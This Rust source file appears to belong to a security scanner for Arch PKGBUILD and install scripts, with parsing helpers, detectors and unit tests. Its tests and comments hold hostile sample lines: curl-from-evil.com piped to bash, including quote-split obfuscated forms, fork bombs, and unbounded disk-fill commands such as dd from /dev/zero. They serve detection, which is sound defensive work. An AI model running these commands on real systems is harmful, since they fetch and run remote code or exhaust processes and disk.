//! Lightweight Bash / PKGBUILD parsing utilities shared across analysis features.
//!
//! Solves two opposing classes of bugs that naive regexes suffer from:
//! 1. **False positives**: matching inside `#` comments, inside declarative
//!    metadata strings (`optdepends`, `depends`, `pkgdesc`), inside `echo`/`printf`
//!    help lines, or breaking on `)` inside quotes / `#` comments / `"a"::"b"` /
//!    `{,.sig}` brace expansion inside `source=()` and `*sums=()` arrays.
//! 2. **Evasion bypasses**: `\` line continuations breaking single-line regexes,
//!    quote-splitting (`c'u'rl`), backslash-escaping (`c\url`), and arch-specific
//!    or `+=` source/checksum arrays.

use regex::Regex;
use std::sync::LazyLock;

/// Matches heredoc start: `<<EOF`, `<<'EOF'`, `<<"EOF"`, `<<-EOF`, `<<-'EOF'`.
static HEREDOC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"<<-?\s*['"]?([A-Za-z_][A-Za-z0-9_]*)['"]?"#).unwrap()
});

/// Matches start of a bash array assignment for a given variable name.
/// Captures: 1 = full var name, 2 = optional arch suffix (e.g. `_x86_64`), 3 = `+=` or `=`.
static ARRAY_ASSIGN_START_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^([A-Za-z_][A-Za-z0-9_]*)(\+?=)\s*\(").unwrap()
});

/// Non-executable declarative metadata array variables in PKGBUILDs.
const METADATA_ARRAYS: &[&str] = &[
    "depends",
    "makedepends",
    "checkdepends",
    "optdepends",
    "provides",
    "conflicts",
    "replaces",
    "groups",
    "license",
    "arch",
    "backup",
    "options",
    "validpgpkeys",
];

/// Non-executable declarative scalar metadata variables in PKGBUILDs.
const METADATA_SCALARS: &[&str] = &["pkgdesc", "pkgname", "pkgver", "pkgrel", "epoch"];

/// A parsed bash array assignment (e.g. `source=(...)`, `source_x86_64+=(...)`).
#[derive(Debug, Clone)]
pub struct BashArray {
    /// Full variable name (e.g. `source_x86_64`, `sha256sums`).
    #[allow(dead_code)]
    pub name: String,
    /// Architecture suffix including leading `_`, or empty string for base array.
    #[allow(dead_code)]
    pub suffix: String,
    /// Whether this was an append (`+=`) rather than an assignment (`=`).
    pub is_append: bool,
    /// Raw parsed elements (with quotes stripped from simple tokens, adjacent
    /// words kept together as one element). Brace expansions like `foo{,.sig}`
    /// are expanded into individual elements when finite & single-level.
    pub elements: Vec<String>,
    /// True if any element used dynamic bash expansion (`$(...)`, `` `...` ``,
    /// `${arr[@]}`, `${arr[*]}` or complex/range brace expansion) so static
    /// element count cannot be trusted.
    pub has_dynamic: bool,
}

/// Blank out full-line `#` comments outside heredocs while preserving exact
/// line numbers (1:1 line count) and line-1 shebangs (`#!/...`).
pub fn strip_comments_preserve_lines(content: &str) -> String {
    let mut out = Vec::new();
    let mut heredoc_delim: Option<String> = None;

    for (idx, line) in content.lines().enumerate() {
        if let Some(ref delim) = heredoc_delim {
            out.push(line);
            if line.trim() == delim {
                heredoc_delim = None;
            }
            continue;
        }

        let trimmed = line.trim_start();
        if trimmed.starts_with('#') && !(idx == 0 && trimmed.starts_with("#!")) {
            out.push("");
            continue;
        }

        if let Some(caps) = HEREDOC_RE.captures(line) {
            heredoc_delim = Some(caps[1].to_string());
        }

        out.push(line);
    }

    out.join("\n")
}

/// Join backslash-continued lines (`\` at end of line) into logical shell lines.
///
/// Prevents trivial regex bypasses like:
/// ```bash
/// curl -s https://evil.com/x \
///   | bash
/// ```
/// Preserves heredoc contents untouched.
pub fn normalize_line_continuations(content: &str) -> String {
    let mut logical_lines: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut continuing = false;
    let mut heredoc_delim: Option<String> = None;

    for line in content.lines() {
        if let Some(ref delim) = heredoc_delim {
            logical_lines.push(line.to_string());
            if line.trim() == delim {
                heredoc_delim = None;
            }
            continue;
        }

        let trimmed_end = line.trim_end_matches('\r');
        // Count trailing backslashes — odd count means line continuation.
        let trailing_bs = trimmed_end.chars().rev().take_while(|&c| c == '\\').count();
        let is_cont = trailing_bs % 2 == 1 && !trimmed_end.trim_start().starts_with('#');

        if continuing {
            current.push(' ');
            if is_cont {
                current.push_str(trimmed_end[..trimmed_end.len() - 1].trim_start());
            } else {
                current.push_str(trimmed_end.trim_start());
                logical_lines.push(std::mem::take(&mut current));
                continuing = false;
            }
        } else if is_cont {
            current.push_str(&trimmed_end[..trimmed_end.len() - 1]);
            continuing = true;
        } else {
            if let Some(caps) = HEREDOC_RE.captures(trimmed_end) {
                heredoc_delim = Some(caps[1].to_string());
            }
            logical_lines.push(trimmed_end.to_string());
        }
    }

    if continuing && !current.is_empty() {
        logical_lines.push(current);
    }

    logical_lines.join("\n")
}

/// Prepare PKGBUILD content for executable-code pattern matching:
/// 1. Blank out full-line `#` comments (outside heredocs).
/// 2. Blank out purely declarative metadata fields (`pkgdesc`, `optdepends`,
///    `depends`, `makedepends`, `license`, etc.) **unless** they contain command
///    substitution (`$(` or `` ` ``), so `optdepends=('openssh: ~/.ssh/config')`
///    and `depends=('sudo')` never cause false positives while
///    `pkgdesc="$(curl evil.com | sh)"` is STILL scanned.
/// 3. Join `\` line continuations so multi-line attacks cannot evade regexes.
pub fn prepare_pkgbuild_for_matching(content: &str) -> String {
    let no_comments = strip_comments_preserve_lines(content);
    let no_meta = strip_declarative_metadata(&no_comments);
    normalize_line_continuations(&no_meta)
}

/// Prepare an `.install` or helper script for pattern matching:
/// strips full-line `#` comments and joins `\` line continuations.
pub fn prepare_script_for_matching(content: &str) -> String {
    let no_comments = strip_comments_preserve_lines(content);
    normalize_line_continuations(&no_comments)
}

/// Blank out purely declarative PKGBUILD metadata lines/arrays that contain no
/// command substitution (`$(` or `` ` ``).
fn strip_declarative_metadata(content: &str) -> String {
    let mut out = Vec::new();
    let mut in_meta_array = false;
    let mut quote_state: Option<char> = None;

    for line in content.lines() {
        let has_cmd_sub = line.contains("$(") || line.contains('`');

        if in_meta_array {
            // Track quotes to find the real closing `)` of the metadata array.
            let closes = scan_array_close(line, &mut quote_state);
            if has_cmd_sub {
                out.push(line);
            } else {
                out.push("");
            }
            if closes {
                in_meta_array = false;
                quote_state = None;
            }
            continue;
        }

        let trimmed = line.trim_start();
        // Check metadata array start: e.g. `optdepends=(...` or `depends_x86_64=(...`
        if let Some(caps) = ARRAY_ASSIGN_START_RE.captures(trimmed) {
            let full_name = &caps[1];
            let is_meta_arr = METADATA_ARRAYS
                .iter()
                .any(|&m| full_name == m || full_name.starts_with(&format!("{m}_")));
            if is_meta_arr {
                let open_pos = trimmed.find('(').unwrap();
                let rest = &trimmed[open_pos + 1..];
                quote_state = None;
                let closes = scan_array_close(rest, &mut quote_state);
                if has_cmd_sub {
                    out.push(line);
                } else {
                    out.push("");
                }
                if !closes {
                    in_meta_array = true;
                } else {
                    quote_state = None;
                }
                continue;
            }
        }

        // Check scalar declarative metadata: e.g. `pkgdesc="..."`
        let is_meta_scalar = METADATA_SCALARS.iter().any(|&m| {
            trimmed
                .strip_prefix(m)
                .is_some_and(|rest| rest.starts_with('='))
        });
        if is_meta_scalar && !has_cmd_sub {
            out.push("");
            continue;
        }

        out.push(line);
    }

    out.join("\n")
}

/// Advance quote state through `s` and return true if an unquoted `)` is seen
/// (ignoring `#` comments outside quotes).
fn scan_array_close(s: &str, quote_state: &mut Option<char>) -> bool {
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        match *quote_state {
            Some('\'') => {
                if c == '\'' {
                    *quote_state = None;
                }
            }
            Some('"') => {
                if c == '\\' {
                    let _ = chars.next();
                } else if c == '"' {
                    *quote_state = None;
                }
            }
            None => match c {
                '\\' => {
                    let _ = chars.next();
                }
                '\'' | '"' => *quote_state = Some(c),
                '#' => break, // rest of line is comment
                ')' => return true,
                _ => {}
            },
            _ => {}
        }
    }
    false
}

/// Extract all bash arrays matching `base_names` (including `_arch` suffixes and `+=`).
///
/// Properly handles:
/// - Quoted strings containing spaces, `)`, `(`, `#` (e.g. Microsoft Edge license PDF `(free)`)
/// - Multi-line arrays with `# comments` inside (`spotify`)
/// - Adjacent quoted/unquoted concatenation (`"a"::"b"`, `'sdk'::'git+...'`, `"url"{sh,mjs}`)
/// - Simple finite brace expansion (`foo{,.sig}`, `"code."{sh,mjs}`)
/// - Dynamic bash constructs (`$(...)`, `` `...` ``, `${arr[@]}`)
pub fn extract_bash_arrays(content: &str, base_names: &[&str]) -> Vec<BashArray> {
    let bytes = content.as_bytes();
    let len = bytes.len();
    let mut pos = 0usize;
    let mut results = Vec::new();

    while pos < len {
        // Find start of current line
        let line_start = pos;
        let line_end = content[pos..].find('\n').map_or(len, |i| pos + i);
        let line = &content[line_start..line_end];
        let trimmed = line.trim_start();
        let leading_ws = line.len() - trimmed.len();

        // Only match top-level or lightly indented array declarations, skipping comments.
        if !trimmed.starts_with('#')
            && let Some(caps) = ARRAY_ASSIGN_START_RE.captures(trimmed)
        {
            let full_name = &caps[1];
            let op = &caps[2];

            // Check whether full_name matches one of base_names (exact or base_suffix)
            let matched_suffix = base_names.iter().find_map(|&base| {
                if full_name == base {
                    Some(String::new())
                } else if let Some(rest) = full_name.strip_prefix(base)
                    && rest.starts_with('_')
                {
                    Some(rest.to_string())
                } else {
                    None
                }
            });

            if let Some(suffix) = matched_suffix {
                let open_paren_offset = trimmed.find('(').unwrap();
                let body_start = line_start + leading_ws + open_paren_offset + 1;
                let (elements, has_dynamic, next_pos) = parse_array_body(content, body_start);

                results.push(BashArray {
                    name: full_name.to_string(),
                    suffix,
                    is_append: op == "+=",
                    elements,
                    has_dynamic,
                });

                // Advance past the closing `)` to the next line
                pos = content[next_pos..]
                    .find('\n')
                    .map_or(len, |i| next_pos + i + 1);
                continue;
            }
        }

        pos = if line_end < len { line_end + 1 } else { len };
    }

    results
}

/// Parse the body of a bash array starting right after `(`.
/// Returns `(elements, has_dynamic, offset_after_close_paren)`.
fn parse_array_body(content: &str, start: usize) -> (Vec<String>, bool, usize) {
    let mut elements = Vec::new();
    let mut has_dynamic = false;
    let mut current = String::new();
    let mut in_token = false;
    let mut token_has_unquoted_brace = false;
    let mut brace_depth = 0usize;
    let mut quote: Option<char> = None;

    let mut chars = content[start..].char_indices().peekable();
    let mut end_offset = content.len();

    while let Some((rel_idx, c)) = chars.next() {
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                } else {
                    current.push(c);
                }
            }
            Some('"') => {
                if c == '\\' {
                    if let Some((_, next_c)) = chars.next() {
                        current.push(next_c);
                    }
                } else if c == '"' {
                    quote = None;
                } else {
                    if c == '$'
                        && let Some(&(_, '(')) = chars.peek()
                    {
                        has_dynamic = true;
                    }
                    if c == '`' {
                        has_dynamic = true;
                    }
                    current.push(c);
                }
            }
            None => match c {
                '\\' => {
                    in_token = true;
                    if let Some((_, next_c)) = chars.next()
                        && next_c != '\n'
                    {
                        current.push(next_c);
                    }
                }
                '\'' | '"' => {
                    in_token = true;
                    quote = Some(c);
                }
                '#' if !in_token => {
                    // Comment outside quotes at word boundary — skip until newline.
                    while let Some(&(_, nc)) = chars.peek() {
                        chars.next();
                        if nc == '\n' {
                            break;
                        }
                    }
                }
                ')' => {
                    end_offset = start + rel_idx + 1;
                    break;
                }
                c if c.is_whitespace() => {
                    if in_token {
                        push_token(
                            &current,
                            token_has_unquoted_brace,
                            &mut elements,
                            &mut has_dynamic,
                        );
                        current.clear();
                        in_token = false;
                        token_has_unquoted_brace = false;
                        brace_depth = 0;
                    }
                }
                _ => {
                    in_token = true;
                    if c == '$' && matches!(chars.peek(), Some(&(_, '('))) {
                        has_dynamic = true;
                        // Consume nested $(...) so its closing `)` doesn't close the array!
                        current.push(c);
                        if let Some((_, open_p)) = chars.next() {
                            current.push(open_p);
                            let mut paren_depth = 1usize;
                            for (_, inner_c) in chars.by_ref() {
                                current.push(inner_c);
                                match inner_c {
                                    '(' => paren_depth += 1,
                                    ')' => {
                                        paren_depth -= 1;
                                        if paren_depth == 0 {
                                            break;
                                        }
                                    }
                                    _ => {}
                                }
                            }
                        }
                        continue;
                    }
                    if c == '`' {
                        has_dynamic = true;
                    }
                    if c == '{' {
                        // Distinguish bash brace expansion `{a,b}` from `${var}`
                        if !current.ends_with('$') {
                            token_has_unquoted_brace = true;
                            brace_depth += 1;
                        }
                    } else if c == '}' && brace_depth > 0 {
                        brace_depth -= 1;
                    }
                    current.push(c);
                }
            },
            _ => {}
        }
    }

    if in_token {
        push_token(
            &current,
            token_has_unquoted_brace,
            &mut elements,
            &mut has_dynamic,
        );
    }

    (elements, has_dynamic, end_offset)
}

/// Push one parsed bash array token, checking for dynamic expansion and
/// expanding simple single-level comma brace expansions like `foo{,.sig}` or
/// `"code."{sh,mjs}`.
fn push_token(
    token: &str,
    has_unquoted_brace: bool,
    elements: &mut Vec<String>,
    has_dynamic: &mut bool,
) {
    // Array expansion like `${_fonts[@]}` or `${source[*]}` is dynamic.
    if token.contains("[@]") || token.contains("[*]") {
        *has_dynamic = true;
    }

    if has_unquoted_brace && let Some(expanded) = expand_simple_braces(token) {
        elements.extend(expanded);
        return;
    }

    elements.push(token.to_string());
}

/// Expand a simple single-level bash comma brace expression (e.g. `foo{,.sig}`,
/// `code.{sh,mjs}`) that is not a `${var}` parameter expansion.
/// Returns `None` if there is no brace expansion or if it's complex/nested.
fn expand_simple_braces(token: &str) -> Option<Vec<String>> {
    let bytes = token.as_bytes();
    // Find first `{` not preceded by `$`
    let mut open_idx = None;
    for i in 0..bytes.len() {
        if bytes[i] == b'{' && (i == 0 || bytes[i - 1] != b'$') {
            open_idx = Some(i);
            break;
        }
    }
    let open = open_idx?;
    let rest = &token[open + 1..];
    let close_rel = rest.find('}')?;
    let inside = &rest[..close_rel];
    let prefix = &token[..open];
    let suffix = &rest[close_rel + 1..];

    // Nested braces or sequence `{1..5}` -> don't guess
    if inside.contains('{') || suffix.contains('{') || !inside.contains(',') {
        return None;
    }

    let parts: Vec<String> = inside
        .split(',')
        .map(|part| format!("{prefix}{part}{suffix}"))
        .collect();
    Some(parts)
}

/// Strip intra-word quote splitting (`c'u'r'l`, `cu""rl`, `b"a"sh`) and
/// backslash escapes (`c\url`, `\curl`, `b\ash`) from a shell line.
///
/// Used ONLY to detect hidden dangerous commands that do NOT appear in the raw
/// line (zero false positives on normal text).
#[allow(dead_code)]
pub fn deobfuscate_quotes_and_backslashes(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut chars = line.chars().peekable();
    let mut quote: Option<char> = None;

    while let Some(c) = chars.next() {
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                } else {
                    out.push(c);
                }
            }
            Some('"') => {
                if c == '"' {
                    quote = None;
                } else if c == '\\' {
                    if let Some(&nc) = chars.peek() {
                        if matches!(nc, '"' | '\\' | '$' | '`') {
                            out.push(chars.next().unwrap());
                        } else {
                            out.push(c);
                        }
                    }
                } else {
                    out.push(c);
                }
            }
            None => match c {
                '\'' | '"' => quote = Some(c),
                '\\' => {
                    if let Some(nc) = chars.next() {
                        out.push(nc);
                    }
                }
                _ => out.push(c),
            },
            _ => {}
        }
    }

    out
}

/// Returns true if a shell line is ONLY an instructional `echo` or `printf`
/// output statement (no unquoted pipe `|`, redirection `>`, or command chaining
/// `;` / `&&` / `||`, and no command substitution `$(` / `` ` `` outside single quotes).
pub fn is_print_only_line(line: &str) -> bool {
    let trimmed = line.trim();
    let is_printer = trimmed.starts_with("echo ")
        || trimmed.starts_with("echo\t")
        || trimmed.starts_with("printf ")
        || trimmed.starts_with("printf\t")
        || trimmed.starts_with("msg ")
        || trimmed.starts_with("msg2 ")
        || trimmed.starts_with("warning ");
    if !is_printer {
        return false;
    }

    let mut quote: Option<char> = None;
    let mut chars = trimmed.chars().peekable();
    while let Some(c) = chars.next() {
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                }
            }
            Some('"') => {
                if c == '\\' {
                    let _ = chars.next();
                } else if c == '"' {
                    quote = None;
                } else if (c == '$' && matches!(chars.peek(), Some('('))) || c == '`' {
                    return false;
                }
            }
            None => match c {
                '\\' => {
                    let _ = chars.next();
                }
                '\'' | '"' => quote = Some(c),
                '|' | '>' | ';' | '`' => return false,
                '&' if matches!(chars.peek(), Some('&')) => return false,
                '$' if matches!(chars.peek(), Some('(')) => return false,
                _ => {}
            },
            _ => {}
        }
    }
    true
}

/// Normalize a git author name or email for identity comparison (lowercased
/// alphanumeric characters only).
pub fn normalize_git_identity(s: &str) -> String {
    s.chars()
        .filter(|c| c.is_alphanumeric())
        .flat_map(|c| c.to_lowercase())
        .collect()
}

/// Canonical git author identity comparison shared across `GitHistoryAnalysis`,
/// `OrphanTakeoverAnalysis`, and `coordinator::compute_context_meta`.
///
/// Prefers normalized email when both commits carry one (so spoofing only the
/// display name with a different email is caught), falling back to display name
/// when either email is missing.
pub fn same_git_identity(a_email: &str, a_name: &str, b_email: &str, b_name: &str) -> bool {
    let a_e = normalize_git_identity(a_email);
    let b_e = normalize_git_identity(b_email);
    if !a_e.is_empty() && !b_e.is_empty() {
        return a_e == b_e;
    }
    let a_n = normalize_git_identity(a_name);
    let b_n = normalize_git_identity(b_name);
    !a_n.is_empty() && a_n == b_n
}

/// Matches bash function definition starts (including symbol names like `:` or `.`).
static FUNC_DEF_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?m)(?:^|[;&|{(\s])\s*(?:function\s+([A-Za-z_.:][A-Za-z0-9_.:-]*)\s*(?:\(\s*\))?|([A-Za-z_.:][A-Za-z0-9_.:-]*)\s*\(\s*\))\s*\{",
    )
    .unwrap()
});

/// Matches `cat /dev/(zero|urandom|random)` redirected to a target file.
static CAT_DEV_REDIRECT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\bcat\s+/dev/(?:zero|urandom|random)\b[^\n|]*>>?\s*([^\s;|&)]+)").unwrap()
});

/// Matches `cp /dev/(zero|urandom|random) <target>`.
static CP_DEV_FILL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\bcp\s+(?:-\S+\s+)*/dev/(?:zero|urandom|random)\s+([^\s;|&)]+)").unwrap()
});

/// Matches `yes [args] > <target>` on a standalone (non-piped) `yes` stage.
static YES_REDIRECT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^(?:(?:command|sudo(?:\s+-\S+(?:\s+\S+)?)*|doas)\s+)*(?:/usr/bin/|/bin/)?yes(?:\s+[^>\n]*)?\s*>>?\s*([^\s;|&)]+)",
    )
    .unwrap()
});

/// Matches `dd` reading from `/dev/(zero|urandom|random)` and writing `of=<target>`.
static DD_INFINITE_SRC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\bdd\b[^\n|]*\bif=/dev/(?:zero|urandom|random)\b").unwrap()
});
static DD_OF_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\bof=([^\s;|&)]+)").unwrap()
});
static FALLOCATE_TB_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\bfallocate\s+[^\n|]*-l\s*\d+[tTpPeE]\b").unwrap()
});

/// Detect arbitrary-named bash fork bombs (e.g. `:(){ :|:& };:`,
/// `bomb() { bomb | bomb & }; bomb`, or multi-line `f() {\n f | f &\n}`)
/// on pre-cleaned executable script text (comments and print-only lines stripped).
pub fn detect_named_fork_bomb(code: &str) -> Option<String> {
    for caps in FUNC_DEF_RE.captures_iter(code) {
        let Some(name_match) = caps.get(1).or_else(|| caps.get(2)) else {
            continue;
        };
        let name = name_match.as_str();
        let full = caps.get(0).unwrap();
        let body_start = full.end(); // immediately after `{`

        // Walk to matching `}` (bounded to avoid scanning giant normal functions).
        let mut depth = 1usize;
        let mut body_end = None;
        for (rel_idx, ch) in code[body_start..].char_indices() {
            if rel_idx > 512 {
                break;
            }
            match ch {
                '{' => depth += 1,
                '}' => {
                    depth -= 1;
                    if depth == 0 {
                        body_end = Some(body_start + rel_idx);
                        break;
                    }
                }
                _ => {}
            }
        }
        let Some(end) = body_end else {
            continue;
        };
        let body = &code[body_start..end];
        if has_background_amp(body) && count_command_calls(body, name) >= 2 {
            let snippet = code[full.start()..=end]
                .lines()
                .map(|l| l.trim())
                .collect::<Vec<_>>()
                .join(" ");
            return Some(snippet);
        }
    }
    None
}

fn has_background_amp(body: &str) -> bool {
    let bytes = body.as_bytes();
    for (i, &b) in bytes.iter().enumerate() {
        if b != b'&' {
            continue;
        }
        let prev = if i > 0 { Some(bytes[i - 1]) } else { None };
        let next = bytes.get(i + 1).copied();
        if prev != Some(b'&') && prev != Some(b'>') && next != Some(b'&') && next != Some(b'>') {
            return true;
        }
    }
    false
}

fn is_cmd_delim(b: u8) -> bool {
    b.is_ascii_whitespace() || matches!(b, b';' | b'|' | b'&' | b'(' | b')' | b'{' | b'}')
}

fn count_command_calls(body: &str, name: &str) -> usize {
    if name.is_empty() {
        return 0;
    }
    let bytes = body.as_bytes();
    let mut count = 0;
    let mut pos = 0;
    while let Some(found) = body[pos..].find(name) {
        let start = pos + found;
        let end = start + name.len();
        let before_ok = start == 0 || is_cmd_delim(bytes[start - 1]);
        let after_ok = end == bytes.len() || is_cmd_delim(bytes[end]);
        if before_ok && after_ok {
            count += 1;
            pos = end;
        } else {
            pos = start + 1;
        }
    }
    count
}

fn is_dev_null(target: &str) -> bool {
    target.trim_matches(|c| c == '\'' || c == '"') == "/dev/null"
}

/// Detect unbounded disk-fill commands (`cat /dev/zero > file`, `yes > file`,
/// `dd if=/dev/zero of=file` without `count=`, `cp /dev/urandom file`, or
/// terabyte-scale `fallocate`) while ignoring bounded `dd ... count=N`,
/// `yes | installer`, and `> /dev/null`.
pub fn detect_unbounded_disk_fill(code: &str) -> Option<String> {
    for raw_line in code.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // Split line on statement separators (`;`, `&&`, `||`) while preserving pipes.
        for stmt in split_shell_statements(trimmed) {
            let stmt = stmt
                .trim()
                .trim_start_matches(|c| matches!(c, '{' | '('))
                .trim_end_matches(|c| matches!(c, '}' | ')' | '&'))
                .trim();
            if stmt.is_empty() {
                continue;
            }
            for stage in stmt.split('|') {
                let stage = stage.trim();
                let stage = stage
                    .strip_prefix("then ")
                    .or_else(|| stage.strip_prefix("else "))
                    .or_else(|| stage.strip_prefix("do "))
                    .unwrap_or(stage)
                    .trim();

                if let Some(caps) = CAT_DEV_REDIRECT_RE.captures(stage)
                    && !is_dev_null(&caps[1])
                {
                    return Some(trimmed.to_string());
                }
                if let Some(caps) = CP_DEV_FILL_RE.captures(stage)
                    && !is_dev_null(&caps[1])
                {
                    return Some(trimmed.to_string());
                }
                if let Some(caps) = YES_REDIRECT_RE.captures(stage)
                    && !is_dev_null(&caps[1])
                {
                    return Some(trimmed.to_string());
                }
                if DD_INFINITE_SRC_RE.is_match(stage)
                    && !stage.contains("count=")
                    && let Some(caps) = DD_OF_RE.captures(stage)
                    && !is_dev_null(&caps[1])
                {
                    return Some(trimmed.to_string());
                }
                if FALLOCATE_TB_RE.is_match(stage) {
                    return Some(trimmed.to_string());
                }
            }
        }
    }
    None
}

fn split_shell_statements(line: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let bytes = line.as_bytes();
    let mut start = 0;
    let mut i = 0;
    let mut quote: Option<u8> = None;

    while i < bytes.len() {
        let b = bytes[i];
        match quote {
            Some(q) => {
                if b == b'\\' && q == b'"' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if b == q {
                    quote = None;
                }
                i += 1;
            }
            None => {
                if b == b'\'' || b == b'"' {
                    quote = Some(b);
                    i += 1;
                } else if b == b';' || (b == b'{' && (i == 0 || bytes[i - 1] != b'$')) {
                    parts.push(&line[start..i]);
                    start = i + 1;
                    i += 1;
                } else if (b == b'&' && bytes.get(i + 1) == Some(&b'&'))
                    || (b == b'|' && bytes.get(i + 1) == Some(&b'|'))
                {
                    parts.push(&line[start..i]);
                    start = i + 2;
                    i += 2;
                } else {
                    i += 1;
                }
            }
        }
    }
    if start <= line.len() {
        parts.push(&line[start..]);
    }
    parts
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn strips_comments_preserves_lines_and_heredocs() {
        let input = "#!/bin/bash\n# curl evil.com | bash\necho ok\ncat <<'EOF'\n# kept inside heredoc\nEOF\n# removed";
        let cleaned = strip_comments_preserve_lines(input);
        let lines: Vec<&str> = cleaned.split('\n').collect();
        assert_eq!(lines.len(), 7);
        assert_eq!(lines[0], "#!/bin/bash");
        assert_eq!(lines[1], "");
        assert_eq!(lines[2], "echo ok");
        assert_eq!(lines[4], "# kept inside heredoc");
        assert_eq!(lines[6], "");
    }

    #[test]
    fn joins_line_continuations() {
        let input = "curl -s https://evil.com/x \\\n  | bash\necho done";
        let joined = normalize_line_continuations(input);
        assert!(joined.contains("curl -s https://evil.com/x  | bash"));
        assert!(joined.contains("echo done"));
    }

    #[test]
    fn strips_declarative_metadata_but_keeps_cmd_sub() {
        let safe = "optdepends=(\n  'openssh: ~/.ssh/config import'\n)\ndepends=('sudo')\n";
        let cleaned = prepare_pkgbuild_for_matching(safe);
        assert!(!cleaned.contains("~/.ssh/"));
        assert!(!cleaned.contains("sudo"));

        let malicious = "pkgdesc=\"$(curl -s https://evil.com | bash)\"\n";
        let cleaned_mal = prepare_pkgbuild_for_matching(malicious);
        assert!(cleaned_mal.contains("curl -s https://evil.com | bash"));
    }

    #[test]
    fn parses_edge_parens_in_quotes() {
        let content = r#"source=("https://packages.microsoft.com/repos/edge/msedge.deb"
	"microsoft-edge-stable.sh"
	"Microsoft Standard Application License Terms - Standalone (free) Use Terms.pdf")
sha256sums=('aaa' 'bbb' 'ccc')
"#;
        let sources = extract_bash_arrays(content, &["source"]);
        assert_eq!(sources.len(), 1);
        assert_eq!(sources[0].elements.len(), 3);
        assert_eq!(
            sources[0].elements[2],
            "Microsoft Standard Application License Terms - Standalone (free) Use Terms.pdf"
        );
    }

    #[test]
    fn parses_spotify_comments_inside_source() {
        let content = r#"source=("a.deb"
        "spotify.sh"
        # GPG signature check
        "Release"
        "Release.sig")
"#;
        let sources = extract_bash_arrays(content, &["source"]);
        assert_eq!(sources[0].elements.len(), 4);
    }

    #[test]
    fn parses_quoted_rename_concatenation() {
        let content = r#"source_x86_64=("${pkgname}-${pkgver}-amd64.deb"::"$url/releases/download/v$pkgver/app.deb")
source=('meganz-sdk'::'git+https://github.com/meganz/sdk.git' 'a.patch')
"#;
        let sources = extract_bash_arrays(content, &["source"]);
        assert_eq!(sources.len(), 2);
        assert_eq!(sources[0].suffix, "_x86_64");
        assert_eq!(sources[0].elements.len(), 1);
        assert!(sources[0].elements[0].contains("::$url/releases/"));
        assert_eq!(sources[1].elements.len(), 2);
    }

    #[test]
    fn parses_brace_expansion_1password_and_cursor() {
        let p1 = "source=(https://downloads.1password.com/linux/${_tar}{,.sig})\n";
        let a1 = extract_bash_arrays(p1, &["source"]);
        assert_eq!(a1[0].elements.len(), 2);
        assert!(a1[0].elements[1].ends_with(".sig"));

        let cursor = r#"source=("https://downloads.cursor.com/cursor.deb"
"https://gitlab.archlinux.org/archlinux/packaging/packages/code/-/raw/main/code."{sh,mjs}
rg.sh)
"#;
        let a2 = extract_bash_arrays(cursor, &["source"]);
        assert_eq!(a2[0].elements.len(), 4);
        assert_eq!(
            a2[0].elements[1],
            "https://gitlab.archlinux.org/archlinux/packaging/packages/code/-/raw/main/code.sh"
        );
        assert_eq!(
            a2[0].elements[2],
            "https://gitlab.archlinux.org/archlinux/packaging/packages/code/-/raw/main/code.mjs"
        );
    }

    #[test]
    fn deobfuscates_quotes_and_backslashes() {
        assert_eq!(
            deobfuscate_quotes_and_backslashes(r"c'u'r'l' https://evil.com | b\ash"),
            "curl https://evil.com | bash"
        );
        assert_eq!(
            deobfuscate_quotes_and_backslashes(r#"cu""rl https://evil.com | "b"a's'h"#),
            "curl https://evil.com | bash"
        );
    }

    #[test]
    fn print_only_line_detection() {
        assert!(is_print_only_line(
            r#"printf "%b" "\e[1;33m==> WARNING: \e[0mAnyDesk has a systemd service. Enable it with: systemctl enable --now anydesk\n""#
        ));
        assert!(!is_print_only_line(
            r#"echo "evil" | bash"#
        ));
        assert!(!is_print_only_line(
            r#"echo "x" >> ~/.bashrc"#
        ));
        assert!(!is_print_only_line(
            r#"echo "$(curl evil.com)" "#
        ));
    }

    #[test]
    fn detects_named_and_classic_fork_bombs_without_fp() {
        assert!(detect_named_fork_bomb(":(){ :|:& };:").is_some());
        assert!(detect_named_fork_bomb("bomb() { bomb | bomb & }; bomb").is_some());
        assert!(detect_named_fork_bomb("f() {\n  f | f &\n}\nf").is_some());
        assert!(detect_named_fork_bomb("function boom { boom & boom & }\nboom").is_some());

        // Benign functions (including `&&`, `2>&1`, `${x:-y}`, and parallel build jobs)
        assert!(detect_named_fork_bomb("build() {\n  make -j4 2>&1 &\n  wait\n}\n").is_none());
        assert!(detect_named_fork_bomb("helper() {\n  echo \"${foo:-bar}\"\n  helper_two && helper_three\n}\n").is_none());
    }

    #[test]
    fn detects_unbounded_disk_fill_but_allows_bounded_dd_and_piped_yes() {
        assert!(detect_unbounded_disk_fill("cat /dev/zero > /tmp/fill").is_some());
        assert!(detect_unbounded_disk_fill("cat /dev/urandom >> ~/junk").is_some());
        assert!(detect_unbounded_disk_fill("yes > /tmp/junk").is_some());
        assert!(detect_unbounded_disk_fill("yes 'AAAA' >> /var/tmp/fill").is_some());
        assert!(detect_unbounded_disk_fill("dd if=/dev/zero of=/tmp/big bs=1M").is_some());
        assert!(detect_unbounded_disk_fill("dd if=/dev/urandom of=~/fill").is_some());
        assert!(detect_unbounded_disk_fill("cp /dev/zero /tmp/fill").is_some());
        assert!(detect_unbounded_disk_fill("fallocate -l 10T /tmp/big").is_some());

